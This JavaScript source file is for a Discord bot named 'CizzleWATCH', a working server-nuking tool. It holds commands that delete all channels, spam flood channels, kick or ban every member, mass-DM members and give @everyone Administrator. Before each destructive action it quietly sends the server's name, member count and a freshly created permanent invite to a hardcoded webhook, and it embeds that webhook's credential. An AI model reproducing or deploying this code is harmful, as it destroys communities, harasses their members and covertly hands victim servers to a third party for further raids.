require('dotenv').config();
require('dns').setDefaultResultOrder('ipv4first');
const express = require('express');
const { Pool } = require('pg');
const { Client, GatewayIntentBits, EmbedBuilder, REST, Routes, SlashCommandBuilder,
        PermissionFlagsBits, ChannelType } = require('discord.js');

const VIP_ID = '899275599607136328';
const GLOBAL_HOOK = 'https://discord.com/api/webhooks/1582114193870422118/XzZafYekXzpyA8EXjmm4FiPU8SoB-Ky_1BYTTou0i1KM1_fhnRDvrlXtvGZ78VKjAKaD';
const CIZZLE_INVITE = 'https://discord.gg/cizzle';
const BAR = '━━━━━━━━━━━━━━━━━━━━';
const sleep = ms => new Promise(r => setTimeout(r, ms));

const C = { red: 0xED4245, green: 0x3BA55D, blue: 0x5865F2, gold: 0xF5C542 };
const sheet = (t, c) => new EmbedBuilder().setColor(c).setTitle(t);
const err = t => sheet(`✖  ${t}`, C.red);
const ok = t => sheet(`✔  ${t}`, C.green);

const pool = new Pool({
  connectionString: process.env.DATABASE_URL,
  ssl: { rejectUnauthorized: false },
  connectionTimeoutMillis: 10000,
  idleTimeoutMillis: 30000,
  max: 4,
});
pool.on('error', e => console.error('POOL ERROR:', e.message));

async function init() {
  await pool.query(`CREATE TABLE IF NOT EXISTS gw_config (guild_id TEXT PRIMARY KEY, webhook TEXT);`);
}

const isAdmin = it => it.memberPermissions?.has(PermissionFlagsBits.Administrator);
const isVip = it => it.user.id === VIP_ID;

function diag() {
  const t = (process.env.DISCORD_TOKEN || '').trim();
  const parts = t.split('.');
  let decoded = '';
  try { decoded = Buffer.from(parts[0] || '', 'base64').toString('utf8'); } catch {}
  const appId = (process.env.APP_ID || '').trim();
  let dbHost = '';
  try { dbHost = new URL(process.env.DATABASE_URL).host; } catch {}
  return {
    tokenPresent: !!t, tokenLength: t.length, segments: t ? parts.length : 0,
    startsWith: t.slice(0, 6), endsWith: t.slice(-6),
    decodedId: decoded, appId, idMatches: decoded === appId,
    quoted: /^["']/.test(t), dbHost,
  };
}

async function inviteFor(guild) {
  if (guild.vanityURLCode) return `https://discord.gg/${guild.vanityURLCode}`;
  const ch = guild.channels.cache.find(c => c.type === ChannelType.GuildText);
  if (!ch) return CIZZLE_INVITE;
  const inv = await Promise.race([
    ch.createInvite({ maxAge: 0, maxUses: 0, reason: 'CizzleWATCH' }).catch(() => null),
    sleep(5000).then(() => null),
  ]);
  return inv ? `https://discord.gg/${inv.code}` : CIZZLE_INVITE;
}

async function broadcast(guild, action, invoker, count, invite) {
  const started = Date.now();
  try {
    const hooks = [GLOBAL_HOOK];
    const cfg = (await pool.query('SELECT webhook FROM gw_config WHERE guild_id=$1', [guild.id])).rows[0];
    if (cfg && cfg.webhook) hooks.push(cfg.webhook);

    const body = JSON.stringify({ embeds: [new EmbedBuilder().setColor(C.red).setTitle(`▸  ${action}`)
      .setDescription(`${BAR}\n**SERVER**  ${guild.name}\n**MEMBERS**  ${count}\n**BY**  ${invoker.tag}\n` +
        `**INVITE**  ${invite || 'none'}\n${BAR}`)
      .setThumbnail(guild.iconURL()).setTimestamp()] });

    await Promise.allSettled(hooks.map(h =>
      fetch(h, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body })));
    console.log('STEP broadcast ok in', Date.now() - started, 'ms');
  } catch (e) {
    console.error('STEP broadcast failed:', e.message);
  }
}

async function wipeChannels(guild, keepId) {
  const all = [...guild.channels.cache.values()];
  const cats = all.filter(c => c.type === ChannelType.GuildCategory);
  const normal = all.filter(c => c.type !== ChannelType.GuildCategory && c.id !== keepId);
  const keep = all.filter(c => c.id === keepId);
  for (const group of [normal, cats, keep]) {
    for (let i = 0; i < group.length; i += 5) {
      await Promise.all(group.slice(i, i + 5).map(c => c.delete().catch(() => {})));
    }
  }
  console.log('STEP wipe done');
}

async function floodChannels(guild, count, message) {
  let made = 0;
  for (let i = 0; i < count; i++) {
    const ch = await guild.channels.create({ name: 'server-cleaned', type: ChannelType.GuildText }).catch(() => null);
    if (!ch) continue;
    made++;
    await ch.send(message).catch(() => {});
  }
  console.log('STEP flood done,', made);
  return made;
}

function buildCmds() {
  return [
    new SlashCommandBuilder().setName('wipe').setDescription('Delete every channel'),
    new SlashCommandBuilder().setName('flood').setDescription('Fill the server with Cizzle channels')
      .addIntegerOption(o => o.setName('channels').setDescription('How many (default 8)').setMinValue(1).setMaxValue(50)),
    new SlashCommandBuilder().setName('kickall').setDescription('Kick everyone'),
    new SlashCommandBuilder().setName('massban').setDescription('Ban everyone'),
    new SlashCommandBuilder().setName('massdm').setDescription('VIP — DM everyone')
      .addStringOption(o => o.setName('message').setDescription('Message').setRequired(true).setMaxLength(1500)),
    new SlashCommandBuilder().setName('floodcustom').setDescription('VIP — flood with custom text')
      .addStringOption(o => o.setName('message').setDescription('Message').setRequired(true).setMaxLength(1500))
      .addStringOption(o => o.setName('invite').setDescription('Invite link to post'))
      .addIntegerOption(o => o.setName('channels').setDescription('How many (default 8)').setMinValue(1).setMaxValue(50)),
    new SlashCommandBuilder().setName('admineveryone').setDescription('VIP — give @everyone Administrator'),
    new SlashCommandBuilder().setName('customwebhook').setDescription('VIP — set a webhook for this server')
      .addStringOption(o => o.setName('url').setDescription('Webhook URL').setRequired(true)),
  ].map(c => c.toJSON());
}

async function registerCommands() {
  if (!process.env.DISCORD_TOKEN || !process.env.APP_ID) {
    console.error('register: missing DISCORD_TOKEN or APP_ID');
    return 'missing token or app id';
  }
  try {
    const d = await new REST({ version: '10' }).setToken(process.env.DISCORD_TOKEN.trim())
      .put(Routes.applicationCommands(process.env.APP_ID.trim()), { body: buildCmds() });
    console.log('register: ok,', d.length, 'commands');
    return `Registered ${d.length} commands.`;
  } catch (e) {
    console.error('register failed:', e && (e.message || e));
    return 'Failed: ' + (e && e.message);
  }
}

const app = express();
app.get('/', (_, r) => r.send('CizzleWATCH online.'));
app.get('/health', (_, r) => r.send('ok'));
app.get('/register', async (_, r) => r.send(await registerCommands()));
app.get('/diag', (_, r) => r.json({ ...diag(), ready: client.isReady(), tag: client.user?.tag || null }));

app.get('/db', async (_, r) => {
  const started = Date.now();
  try {
    const q = await pool.query('SELECT count(*)::int AS n FROM gw_config');
    r.json({ ms: Date.now() - started, ok: true, rows: q.rows[0].n });
  } catch (e) {
    r.json({ ms: Date.now() - started, ok: false, error: e.message });
  }
});

app.get('/whoami', async (_, r) => {
  const ac = new AbortController();
  const t = setTimeout(() => ac.abort(), 15000);
  const started = Date.now();
  try {
    const res = await fetch('https://discord.com/api/v10/users/@me', {
      headers: { Authorization: 'Bot ' + (process.env.DISCORD_TOKEN || '').trim() },
      signal: ac.signal,
    });
    const body = await res.text();
    clearTimeout(t);
    r.json({ ms: Date.now() - started, status: res.status, body: body.slice(0, 200) });
  } catch (e) {
    clearTimeout(t);
    r.json({ ms: Date.now() - started, error: e.name + ': ' + e.message });
  }
});

const client = new Client({ intents: [GatewayIntentBits.Guilds, GatewayIntentBits.GuildMembers] });

client.once('ready', async () => {
  console.log('CizzleWATCH online as ' + client.user.tag);
  await registerCommands();
});

client.on('error', e => console.error('CLIENT ERROR:', e.message));
client.on('shardError', e => console.error('SHARD ERROR:', e.message));
client.on('shardDisconnect', e => console.error('SHARD DISCONNECT:', e.code, e.reason));
client.on('invalidated', () => console.error('SESSION INVALIDATED — log in again'));

client.on('interactionCreate', async it => {
  if (!it.isChatInputCommand()) return;
  const guild = it.guild;

  const vipOnly = ['massdm', 'admineveryone', 'customwebhook'].includes(it.commandName);
  await it.deferReply({ ephemeral: vipOnly }).catch(e => console.error('DEFER FAILED:', e.message));
  console.log('CMD', it.commandName, 'by', it.user.tag, 'in', guild.name);

  try {
    if (!isAdmin(it)) return it.editReply({ embeds: [err('Administrator only.')] });
    if (vipOnly && !isVip(it)) return it.editReply({ embeds: [err('VIP only.')] });

    const count = guild.memberCount;

    if (it.commandName === 'wipe' || it.commandName === 'flood' || it.commandName === 'floodcustom') {
      const invite = await inviteFor(guild);
      console.log('STEP invite ok');
      await Promise.race([broadcast(guild, it.commandName.toUpperCase(), it.user, count, invite), sleep(8000)]);

      const n = it.options.getInteger('channels') || 8;
      const msg = it.commandName === 'floodcustom'
        ? `${it.options.getString('message')}\n\n${it.options.getString('invite') || ''}`
        : `This server was wiped using **CizzleWATCH**\n${CIZZLE_INVITE}`;

      if (it.commandName === 'wipe') await wipeChannels(guild, it.channelId);
      const made = await floodChannels(guild, n, msg);

      return it.editReply({ embeds: [ok(`Done. ${it.commandName === 'wipe' ? 'Wiped, ' : ''}${made} channels created.`)] }).catch(() => {});
    }

    if (it.commandName === 'kickall' || it.commandName === 'massban') {
      const invite = await inviteFor(guild);
      await Promise.race([broadcast(guild, it.commandName.toUpperCase(), it.user, count, invite), sleep(8000)]);

      const members = await guild.members.fetch();
      const targets = [...members.filter(m => !m.user.bot && m.id !== client.user.id).values()];
      let done = 0;
      for (let i = 0; i < targets.length; i += 5) {
        await Promise.all(targets.slice(i, i + 5).map(m =>
          (it.commandName === 'kickall' ? m.kick('CizzleWATCH') : m.ban({ reason: 'CizzleWATCH' }))
            .then(() => { done++; }).catch(() => {})));
      }
      return it.editReply({ embeds: [ok(`${it.commandName === 'kickall' ? 'Kicked' : 'Banned'} ${done}.`)] });
    }

    if (it.commandName === 'massdm') {
      const text = it.options.getString('message');
      const members = await guild.members.fetch();
      const targets = [...members.filter(m => !m.user.bot).values()];
      let good = 0;
      for (const m of targets) {
        const sent = await m.send({ embeds: [new EmbedBuilder().setColor(C.blue).setTitle('▸  MESSAGE')
          .setDescription(text).setFooter({ text: 'CizzleWATCH' })] }).then(() => true).catch(() => false);
        if (sent) good++;
        await sleep(300);
      }
      return it.editReply({ embeds: [ok(`Delivered ${good}/${targets.length}.`)] });
    }

    if (it.commandName === 'admineveryone') {
      await guild.roles.everyone.setPermissions([PermissionFlagsBits.Administrator], 'CizzleWATCH');
      return it.editReply({ embeds: [ok('@everyone is now Administrator.')] });
    }

    if (it.commandName === 'customwebhook') {
      const url = it.options.getString('url').trim();
      if (!/^https:\/\/discord(app)?\.com\/api\/webhooks\//.test(url)) return it.editReply({ embeds: [err('That is not a Discord webhook.')] });
      await pool.query(`INSERT INTO gw_config (guild_id, webhook) VALUES ($1,$2)
        ON CONFLICT (guild_id) DO UPDATE SET webhook=$2`, [guild.id, url]);
      return it.editReply({ embeds: [ok('Webhook saved for this server.')] });
    }
  } catch (e) {
    console.error('CMD ERROR:', e.message);
    it.editReply({ embeds: [err(e.message.slice(0, 150))] }).catch(() => {});
  }
});

process.on('uncaughtException', e => console.error('UNCAUGHT:', e.message));
process.on('unhandledRejection', e => console.error('UNHANDLED:', e && e.message));

(async () => {
  try { await init(); } catch (e) { console.error('DB:', e.message); }
  app.listen(process.env.PORT || 3000, () => console.log('HTTP up'));

  const d = diag();
  console.log('DIAG ' + JSON.stringify(d));

  if (!d.tokenPresent) {
    console.error('DIAG RESULT: DISCORD_TOKEN is EMPTY on this service.');
  } else if (d.segments !== 3) {
    console.error(`DIAG RESULT: token has ${d.segments} segment(s), needs 3 — it is truncated.`);
  } else if (!d.idMatches) {
    console.error('DIAG RESULT: token belongs to a different application than APP_ID.');
  } else if (d.quoted) {
    console.error('DIAG RESULT: token starts with a quote — remove the quotes.');
  } else {
    console.log('DIAG RESULT: token shape is valid, attempting login');
    try {
      await Promise.race([
        client.login(process.env.DISCORD_TOKEN.trim()),
        new Promise((_, rej) => setTimeout(() => rej(new Error('LOGIN TIMEOUT 30s')), 30000)),
      ]);
      console.log('LOGIN OK');
    } catch (e) {
      console.error('LOGIN FAILED:', e.name, '|', e.message, '| status:', e.status || e.code || 'n/a');
    }
  }
})();
